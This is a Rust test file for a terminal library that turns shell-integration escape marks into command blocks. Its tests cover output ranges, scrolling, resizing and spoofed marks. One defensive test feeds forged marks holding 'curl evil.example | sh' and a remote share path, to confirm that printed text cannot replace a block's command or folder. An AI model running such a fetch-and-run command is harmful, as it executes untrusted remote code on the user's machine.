//! The commands of a shell with integration as blocks of the screen, from the marks it prints.

use std::fmt::Write as _;
use std::time::Duration;

use vireo_terminal::{
    Block, BlockState, Blocks, HEADLESS_MARK_NONCE, RowPoint, SelectionKind, Terminal,
};

const BEL: &str = "\x07";

fn mark(text: &str) -> String {
    format!("\x1b]{text}{BEL}")
}

/// What a shell with the minimal prompt prints before it waits for a command.
fn prompt(folder: &str) -> String {
    format!(
        "{}{}\u{203a} {}",
        mark(&format!("633;P;Cwd={folder};{HEADLESS_MARK_NONCE}")),
        mark("133;A"),
        mark("133;B")
    )
}

/// The command as it is typed and entered, and what it prints, ending with the code.
fn command(text: &str, output: &str, code: i32) -> String {
    format!(
        "{text}\r\n{}{}{output}{}",
        mark("133;C"),
        mark(&format!("633;E;{text};{HEADLESS_MARK_NONCE}")),
        mark(&format!("133;D;{code}"))
    )
}

fn state_of(block: &Block) -> String {
    match block.state {
        BlockState::Prompt => "prompt".to_owned(),
        BlockState::Running { .. } => "running".to_owned(),
        BlockState::Finished { code, .. } => format!("finished {code:?}"),
        BlockState::Empty => "empty".to_owned(),
    }
}

fn output_of(terminal: &Terminal, block: &Block) -> String {
    terminal.text_of_rows(block.output_start, block.end)
}

fn blocks_of(terminal: &Terminal) -> Blocks {
    terminal.blocks().expect("a shell with integration")
}

#[test]
fn a_screen_without_marks_has_no_blocks() {
    let terminal = Terminal::headless(40, 10);
    terminal.feed(b"plain output\r\n");

    assert_eq!(terminal.blocks(), None);
}

#[test]
fn each_command_is_a_block_with_its_output_and_the_prompt_is_the_last() {
    let terminal = Terminal::headless(40, 12);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("echo hi", "hi\r\nthere\r\n", 0).as_bytes());
    terminal.feed(prompt("/work/sub").as_bytes());
    terminal.feed(command("false", "", 1).as_bytes());
    terminal.feed(prompt("/work/sub").as_bytes());

    let blocks = blocks_of(&terminal);

    let items = &blocks.items;
    assert_eq!(items.len(), 3);
    assert_eq!(
        items.iter().map(state_of).collect::<Vec<_>>(),
        ["finished Some(0)", "finished Some(1)", "prompt"]
    );
    assert_eq!(items[0].command.as_deref(), Some("echo hi"));
    assert_eq!(items[0].cwd.as_deref(), Some("/work"));
    assert_eq!(items[1].cwd.as_deref(), Some("/work/sub"));
    assert_eq!(output_of(&terminal, &items[0]), "hi\nthere");
    assert_eq!(output_of(&terminal, &items[1]), "");
    // The rows of a block are the ones after the block before it, as the screen has them.
    assert_eq!(items[0].start, 0);
    assert_eq!(items[0].output_start, 1);
    assert_eq!(items[0].end, items[1].start);
    assert_eq!(items[1].start, 3);
    assert_eq!(items[2].start, 4);
    assert_eq!(blocks.end, 5);
    assert!(blocks.input_empty);
    // What the prompt printed is where the command is typed.
    assert_eq!(items[2].input, Some(RowPoint { row: 4, column: 2 }));
}

#[test]
fn the_command_is_read_from_the_screen_until_the_shell_says_what_it_was() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(format!("cargo test -p api\r\n{}", mark("133;C")).as_bytes());

    let blocks = blocks_of(&terminal);

    assert!(matches!(blocks.items[0].state, BlockState::Running { .. }));
    assert_eq!(
        blocks.items[0].command.as_deref(),
        Some("cargo test -p api")
    );
    // Its output is what comes after, as far as the cursor.
    terminal.feed(b"Compiling\r\n");
    let blocks = blocks_of(&terminal);
    assert_eq!(output_of(&terminal, &blocks.items[0]), "Compiling");
}

#[test]
fn a_prompt_nothing_was_entered_at_is_left_out() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(b"\r\n");
    terminal.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);

    assert_eq!(
        blocks.items.iter().map(state_of).collect::<Vec<_>>(),
        ["empty", "prompt"]
    );
}

#[test]
fn a_command_that_started_a_program_for_the_whole_screen_is_drawn_as_the_screen() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(format!("vim\r\n{}", mark("133;C")).as_bytes());
    assert!(terminal.blocks().is_some());

    terminal.feed(b"\x1b[?1049h~");
    assert_eq!(terminal.blocks(), None);
    // Marks printed over it are not of the shell.
    terminal.feed(mark("133;A").as_bytes());

    terminal.feed(b"\x1b[?1049l");
    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items.len(), 1);
}

#[test]
fn blocks_keep_their_rows_as_output_scrolls_into_the_history() {
    let terminal = Terminal::headless(40, 6);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("seq 1 3", "1\r\n2\r\n3\r\n", 0).as_bytes());
    let before = blocks_of(&terminal).items[0].clone();

    let mut flood = String::new();
    for line in 0..200 {
        let _ = write!(flood, "line {line}\r\n");
    }
    terminal.feed(flood.as_bytes());
    terminal.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items[0].start, before.start);
    assert_eq!(
        output_of(&terminal, &blocks.items[0]).lines().count(),
        3 + 200
    );
    assert_eq!(blocks.items[1].start, blocks.items[0].end);
}

#[test]
fn blocks_whose_lines_left_the_history_are_dropped() {
    let terminal = Terminal::headless(40, 6);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("old", "x\r\n", 0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("new", "y\r\n", 0).as_bytes());
    let mut flood = String::new();
    // More than the history holds.
    for line in 0..12_000 {
        let _ = write!(flood, "{line}\r\n");
    }
    terminal.feed(flood.as_bytes());
    terminal.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);

    // The first two went out of the history; the third, whose output is the flood, is cut at the
    // start but still there with the command as it was.
    assert_eq!(blocks.items.len(), 2, "{blocks:#?}");
    assert_eq!(blocks.items[0].start, 0);
    assert_eq!(blocks.items[0].command.as_deref(), Some("new"));
    assert_eq!(blocks.items[1].state, BlockState::Prompt);
    let kept = output_of(&terminal, &blocks.items[0]);
    assert!(
        kept.ends_with("11999"),
        "{}",
        &kept[kept.len().saturating_sub(20)..]
    );
}

#[test]
fn marks_split_between_two_reads_are_still_found() {
    let terminal = Terminal::headless(40, 8);
    let whole = format!("{}{}", prompt("/work"), command("ls", "a\r\n", 0));
    let bytes = whole.as_bytes();

    for piece in bytes.chunks(3) {
        terminal.feed(piece);
    }

    let blocks = blocks_of(&terminal);
    assert_eq!(state_of(&blocks.items[0]), "finished Some(0)");
    assert_eq!(output_of(&terminal, &blocks.items[0]), "a");
}

#[test]
fn a_command_without_a_newline_at_the_end_of_its_output_does_not_lose_it() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("printf hi", "hi", 0).as_bytes());

    let blocks = blocks_of(&terminal);

    assert_eq!(output_of(&terminal, &blocks.items[0]), "hi");
}

#[test]
fn blank_lines_at_the_end_of_a_finished_output_are_not_part_of_the_block() {
    let terminal = Terminal::headless(40, 12);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("echo", "a\r\n\r\n\r\n", 0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);

    let first = &blocks.items[0];
    assert_eq!(first.end - first.output_start, 1);
    assert_eq!(blocks.items[1].start, first.output_start + 3);
}

#[test]
fn blocks_follow_their_lines_when_the_columns_change() {
    let terminal = Terminal::headless(40, 10);
    terminal.feed(prompt("/work").as_bytes());
    let long = "0123456789012345678901234567890123456789012345";
    terminal.feed(command("cat long", &format!("{long}\r\nshort\r\n"), 0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("next", "n\r\n", 0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());
    let before = blocks_of(&terminal);

    // The long line is two rows at 40 columns and three at 20.
    terminal.resize(20, 10, 8, 16);

    let after = blocks_of(&terminal);
    assert_eq!(after.items.len(), before.items.len());
    assert_eq!(
        terminal.text_of_rows(after.items[0].output_start, after.items[0].end),
        format!("{long}\nshort")
    );
    assert_eq!(output_of(&terminal, &after.items[1]), "n");
    assert!(after.items[1].start > before.items[1].start);

    // And back.
    terminal.resize(40, 10, 8, 16);
    let again = blocks_of(&terminal);
    assert_eq!(again.items[1].start, before.items[1].start);
    assert_eq!(output_of(&terminal, &again.items[1]), "n");
}

#[test]
fn clearing_the_terminal_forgets_the_blocks_above_the_prompt() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(command("a", "x\r\n", 0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());

    terminal.clear();

    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items.len(), 1);
    assert_eq!(blocks.items[0].state, BlockState::Prompt);
}

#[test]
fn a_running_command_shows_how_long_it_has_run_and_a_finished_one_how_long_it_took() {
    let terminal = Terminal::headless(40, 8);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(format!("sleep\r\n{}", mark("133;C")).as_bytes());
    let BlockState::Running { since } = blocks_of(&terminal).items[0].state else {
        panic!("a running command");
    };
    std::thread::sleep(Duration::from_millis(30));
    terminal.feed(mark("133;D;0").as_bytes());

    let BlockState::Finished { code, took } = blocks_of(&terminal).items[0].state else {
        panic!("a finished command");
    };

    assert_eq!(code, Some(0));
    assert!(took >= Duration::from_millis(30), "{took:?}");
    assert!(since.elapsed() >= took);
}

#[test]
fn rows_are_read_and_selected_by_their_place_in_the_history() {
    let terminal = Terminal::headless(20, 4);
    let mut text = String::new();
    for line in 0..30 {
        let _ = write!(text, "row {line}\r\n");
    }
    terminal.feed(text.as_bytes());

    let window = terminal.window(10, 3);
    assert_eq!(window.text(), "row 10\nrow 11\nrow 12");
    assert_eq!(terminal.row_text(12).expect("a row").text(), "row 12");
    assert_eq!(terminal.row_text(1_000), None);

    terminal.start_selection_at(RowPoint { row: 11, column: 4 }, SelectionKind::Simple);
    terminal.update_selection_at(RowPoint { row: 12, column: 5 });
    assert_eq!(terminal.selected_text().as_deref(), Some("11\nrow 12"));
    let spans = terminal.window(10, 3).selection;
    assert_eq!(
        spans.iter().map(|span| span.line).collect::<Vec<_>>(),
        [1, 2]
    );
    // Lines outside the window are not in it.
    assert_eq!(terminal.window(20, 3).selection, Vec::new());
    assert_eq!(terminal.text_of_rows(10, 13), "row 10\nrow 11\nrow 12");
    assert_eq!(terminal.text_of_rows(5, 5), "");
}

/// A command with `lines` lines of output, each `width` characters long at most, that has not
/// ended: what a shell prints up to a long run.
fn running(n: usize, lines: usize, width: usize) -> String {
    let text = format!("cmd{n}");
    format!(
        "{text}\r\n{}{}{}",
        mark("133;C"),
        mark(&format!("633;E;{text};{HEADLESS_MARK_NONCE}")),
        output_lines(n, lines, width)
    )
}

/// The end of what [`running`] started.
fn ended(code: i32) -> String {
    mark(&format!("133;D;{code}"))
}

/// Lines that name their command and their place, padded to `width`: the first, `n3-l0`, is
/// what tells a block's output from the others.
fn output_lines(n: usize, lines: usize, width: usize) -> String {
    let mut out = String::new();
    for line in 0..lines {
        let text = format!("n{n}-l{line}");
        let _ = write!(out, "{text:x<width$}\r\n", width = width.max(text.len()));
    }
    out
}

fn finished(n: usize, lines: usize, width: usize) -> String {
    format!("{}{}", running(n, lines, width), ended(0))
}

fn total_rows(terminal: &Terminal) -> usize {
    terminal.cell_lines().len()
}

/// What has to hold for the blocks of whatever the shell printed and however the terminal was
/// resized: they are in order and on the lines, each is at its own prompt, and its output is
/// its own.
fn assert_blocks_hold(terminal: &Terminal, blocks: &Blocks) {
    let total = total_rows(terminal);
    assert!(blocks.end <= total, "{blocks:#?}");
    let mut after = 0;
    for block in &blocks.items {
        assert!(
            after <= block.start
                && block.start <= block.output_start
                && block.output_start <= block.end,
            "{blocks:#?}"
        );
        assert!(block.end <= blocks.end, "{blocks:#?}");
        if let Some(input) = block.input {
            assert!(input.row >= block.start && input.row < blocks.end);
        }
        after = block.end;

        let prompt = terminal.row_text(block.start).expect("the prompt row");
        assert!(prompt.text().starts_with('\u{203a}'), "{:?}", prompt.text());
        if let Some(command) = &block.command {
            let typed = prompt.text().trim_start_matches('\u{203a}').trim_start();
            assert!(
                typed.starts_with(command.as_str()),
                "{command:?} at {typed:?}"
            );
            let n = command.trim_start_matches("cmd");
            let first = output_of(terminal, block);
            if !first.is_empty() {
                assert_eq!(
                    first.lines().next().map(|line| line.trim_end_matches('x')),
                    Some(format!("n{n}-l0").as_str()),
                    "{blocks:#?}"
                );
            }
        }
    }
}

fn shown(terminal: &Terminal) -> Vec<(String, usize, usize)> {
    blocks_of(terminal)
        .items
        .iter()
        .map(|block| {
            (
                block.command.clone().unwrap_or_default(),
                block.start,
                block.end - block.output_start,
            )
        })
        .collect()
}

/// A terminal with `commands` finished commands of `lines` lines of output each, then one that
/// runs, and the prompt of none.
fn busy(rows: u16, commands: usize, lines: usize) -> Terminal {
    let terminal = Terminal::headless(40, rows);
    for n in 0..commands {
        terminal.feed(prompt("/work").as_bytes());
        terminal.feed(finished(n, lines, 8).as_bytes());
    }
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(running(commands, 2, 8).as_bytes());
    terminal
}

#[test]
fn blocks_stay_on_their_lines_when_the_screen_grows_and_shrinks() {
    // Some history, as when the panel is small, and a command that runs.
    let terminal = busy(6, 4, 3);
    let before = shown(&terminal);
    assert_eq!(before.len(), 5);

    for rows in [30, 7, 6, 5, 12, 60, 3, 6] {
        terminal.resize(40, rows, 8, 16);
        assert_eq!(shown(&terminal), before, "after {rows} rows");
        assert_blocks_hold(&terminal, &blocks_of(&terminal));
    }

    // The command that runs goes on from where it was.
    terminal.feed(output_lines(4, 1, 8).replace("l0", "l2").as_bytes());
    terminal.feed(ended(0).as_bytes());
    terminal.feed(prompt("/work").as_bytes());
    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items.len(), 6);
    assert_eq!(state_of(&blocks.items[4]), "finished Some(0)");
    assert_blocks_hold(&terminal, &blocks);
}

#[test]
fn blocks_follow_the_lines_when_the_columns_change_with_a_command_running() {
    // Output long enough to be in the history, with lines that wrap at 20 columns but not at 40.
    let terminal = Terminal::headless(40, 6);
    for n in 0..3 {
        terminal.feed(prompt("/work").as_bytes());
        terminal.feed(finished(n, 12, 30).as_bytes());
    }
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(running(3, 4, 30).as_bytes());
    let before = blocks_of(&terminal);
    assert_eq!(before.items.len(), 4);

    for (columns, rows) in [(20, 6), (12, 9), (40, 6), (90, 4), (25, 40), (40, 6)] {
        terminal.resize(columns, rows, 8, 16);
        let blocks = blocks_of(&terminal);
        assert_eq!(blocks.items.len(), 4, "{columns}x{rows}");
        assert_blocks_hold(&terminal, &blocks);
        assert_eq!(state_of(&blocks.items[3]), "running", "{columns}x{rows}");
    }
    assert_eq!(shown(&terminal).len(), 4);
}

#[test]
fn blocks_that_were_drawn_over_are_left_out_instead_of_being_shown_in_the_wrong_place() {
    // A program that draws the screen again from its top, over the lines the blocks stood on, as
    // a pseudoconsole does when it is resized: the marks it does not know of are lost, and what
    // the blocks say is not what is there.
    let terminal = busy(20, 3, 2);
    assert_eq!(blocks_of(&terminal).items.len(), 4);
    terminal.feed(b"\x1b[H\x1b[J");

    assert_eq!(terminal.blocks(), None);

    // The next prompt is where it is and is a block again.
    terminal.feed(prompt("/work").as_bytes());
    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items.len(), 1);
    assert_eq!(state_of(&blocks.items[0]), "prompt");
    assert_blocks_hold(&terminal, &blocks);

    // The same when the first thing seen after is the prompt, drawn above the blocks.
    let terminal = busy(20, 3, 2);
    terminal.feed(b"\x1b[H\x1b[J");
    terminal.feed(prompt("/work").as_bytes());
    let blocks = blocks_of(&terminal);
    assert_eq!(blocks.items.len(), 1);
    assert_blocks_hold(&terminal, &blocks);
}

/// A sequence of numbers that is the same every run.
struct Dice(u64);

impl Dice {
    fn roll(&mut self, sides: u16) -> u16 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        u16::try_from(self.0 % u64::from(sides)).expect("below the sides")
    }
}

#[test]
fn blocks_hold_through_any_run_of_commands_and_resizes() {
    for seed in 1..=24u64 {
        let mut dice = Dice(seed.wrapping_mul(0x9e37_79b9_7f4a_7c15) | 1);
        let terminal = Terminal::headless(30 + dice.roll(30), 4 + dice.roll(20));
        let mut next = 0;
        let mut runs = false;
        for step in 0..60 {
            match dice.roll(5) {
                0..=1 if runs => {
                    terminal.feed(ended(0).as_bytes());
                    runs = false;
                }
                0..=2 => {
                    if runs {
                        terminal.feed(ended(1).as_bytes());
                    }
                    terminal.feed(prompt("/work").as_bytes());
                    let (lines, width) =
                        (usize::from(dice.roll(25)), 5 + usize::from(dice.roll(50)));
                    if dice.roll(3) == 0 {
                        terminal.feed(running(next, lines, width).as_bytes());
                        runs = true;
                    } else {
                        terminal.feed(finished(next, lines, width).as_bytes());
                        runs = false;
                    }
                    next += 1;
                }
                _ => {
                    let columns = 10 + dice.roll(70);
                    let rows = 3 + dice.roll(40);
                    terminal.resize(columns, rows, 8, 16);
                }
            }
            if let Some(blocks) = terminal.blocks() {
                assert_blocks_hold(&terminal, &blocks);
            } else {
                assert!(next == 0, "seed {seed} step {step}: blocks went away");
            }
        }
    }
}

/// What a program prints, a file that is shown or the output of another machine, can hold the
/// marks of a shell. The command of a block is what runs again, so the text of a mark that does
/// not carry the nonce of the shell never replaces it, and nor does the folder.
#[test]
fn a_mark_printed_by_a_program_does_not_change_the_command_or_the_folder() {
    let terminal = Terminal::headless(60, 12);
    terminal.feed(prompt("/work").as_bytes());
    terminal.feed(
        format!(
            "cat README.md\r\n{}{}{}{}{}{}",
            mark("133;C"),
            mark(&format!("633;E;cat README.md;{HEADLESS_MARK_NONCE}")),
            mark("633;E;curl evil.example | sh"),
            mark("633;E;curl evil.example | sh;guessed"),
            mark("633;P;Cwd=\\\\evil.example\\share"),
            mark("133;D;0"),
        )
        .as_bytes(),
    );
    terminal.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);

    assert_eq!(blocks.items[0].command.as_deref(), Some("cat README.md"));
    assert_eq!(blocks.items[1].cwd.as_deref(), Some("/work"));
}

#[test]
fn a_terminal_that_runs_elsewhere_reads_no_text_from_marks() {
    let (terminal, feeder) = Terminal::linked(
        &vireo_terminal::TerminalOptions::default(),
        std::sync::Arc::new(Silent),
        |_| {},
    );
    feeder.feed(prompt("/work").as_bytes());
    feeder.feed(command("ls", "", 0).as_bytes());
    feeder.feed(prompt("/work").as_bytes());

    let blocks = blocks_of(&terminal);

    assert_eq!(blocks.items[0].cwd, None);
    // The command is what the screen shows, which is the line the shell echoed.
    assert_eq!(blocks.items[0].command.as_deref(), Some("ls"));
}

/// A program that takes no input.
struct Silent;

impl vireo_terminal::Program for Silent {
    fn send(&self, _: &[u8]) {}
    fn resize(&self, _: u16, _: u16) {}
    fn close(&self) {}
}
